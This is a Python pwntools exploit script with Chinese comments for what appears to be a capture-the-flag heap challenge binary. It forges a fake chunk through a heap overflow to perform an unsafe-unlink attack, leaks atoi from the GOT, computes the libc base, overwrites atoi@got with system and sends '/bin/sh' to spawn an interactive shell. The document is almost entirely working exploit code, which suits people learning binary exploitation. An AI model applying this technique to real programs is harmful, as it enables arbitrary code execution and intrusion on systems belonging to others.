



```python
from pwn import *
from LibcSearcher import *

# context.arch = 'i386'
context.arch='amd64'
context.os = 'linux'
context.log_level = 'debug'

p=process('./d')
e = ELF('./d')

# 首先是写函数来模拟增删改查四种api，之后只能用这四个函数与程序进行交互
def show_item():
    p.sendlineafter(b"Your choice:", b"1")
 
 
def add_item(length, name):
    p.sendlineafter(b"Your choice:", b"2")
    p.sendlineafter(b"Please enter the length of item name:", str(length).encode())
    p.sendlineafter(b"Please enter the name of item:", name.encode())
 
 
def change_item(index, length, name):
    p.sendlineafter(b"Your choice:", b"3")
    p.sendlineafter(b"Please enter the index of item:", str(index).encode())
    p.sendlineafter(b"Please enter the length of item name:", str(length).encode())
    p.sendlineafter(b"Please enter the new name of the item:", name)
 
 
def remove_item(index):
    p.sendlineafter(b"Your choice:", b"4")
    p.sendlineafter(b"Please enter the index of item:", str(index).encode())
 
 
bss = 0x6020c8  # bss节基址，change_item根据bss[0]来找修改的目标内存

add_item(0x80, "fake_chunk")  # 申请一块0x80B的内存构造fake_chunk
add_item(0x80, "f")  # chunk_f
add_item(0x10, "other")

# 构造fake_chunk[prev_size, size, fd, bk, data]
payload = p64(0) + p64(0x81) + p64(bss - 3 * 8) + p64(bss - 2 * 8) + b'a' * (0x80 - 0x20)
# 覆盖f的prev_size和size
payload += p64(0x80) + p64(0x90)
change_item(index=0, length=len(payload), name=payload)  # 利用change的堆溢出漏洞将payload写入堆中
remove_item(index=1)  # free(f)，之后bss[0]=bss-3*8。这样一来只要向chunk0写数据就等于向bss-3*8处写数据

# 读取atoi()在got表中的地址atoi@got，写入到bss[0]处
atoi_got = e.got['atoi']
payload = p64(0) * 3 + p64(atoi_got)
change_item(0, len(payload), payload)
# show泄露atoi()地址，打印出来
show_item()
p.recvuntil(b"0 : ")
atoi_addr = u64(p.recv(6).ljust(8, b"\x00"))  # 接收6个字节。填充成8字节，转为64位整数
success("atoi_addr:%x" % atoi_addr)
libc_base = atoi_addr - 0x36e80  # 计算出libc的基址=atoi在内存中的地址-atoi相对libc的地址
success("libc_base:%x" % libc_base)

# 由于此时bss[0]=atoi在got中的地址，所以程序会认为此处是chunk，写入system的地址。从而将GOT表中原来atoi地址的位置覆盖成system函数的内存地址
change_item(0, 8, p64(libc_base + 0x45390))
# 发送"/bin/p"，程序会将其传给之前atoi位置的system函数，执行shell
p.sendlineafter(b"Your choice:", b"/bin/sh\x00")

p.interactive()
```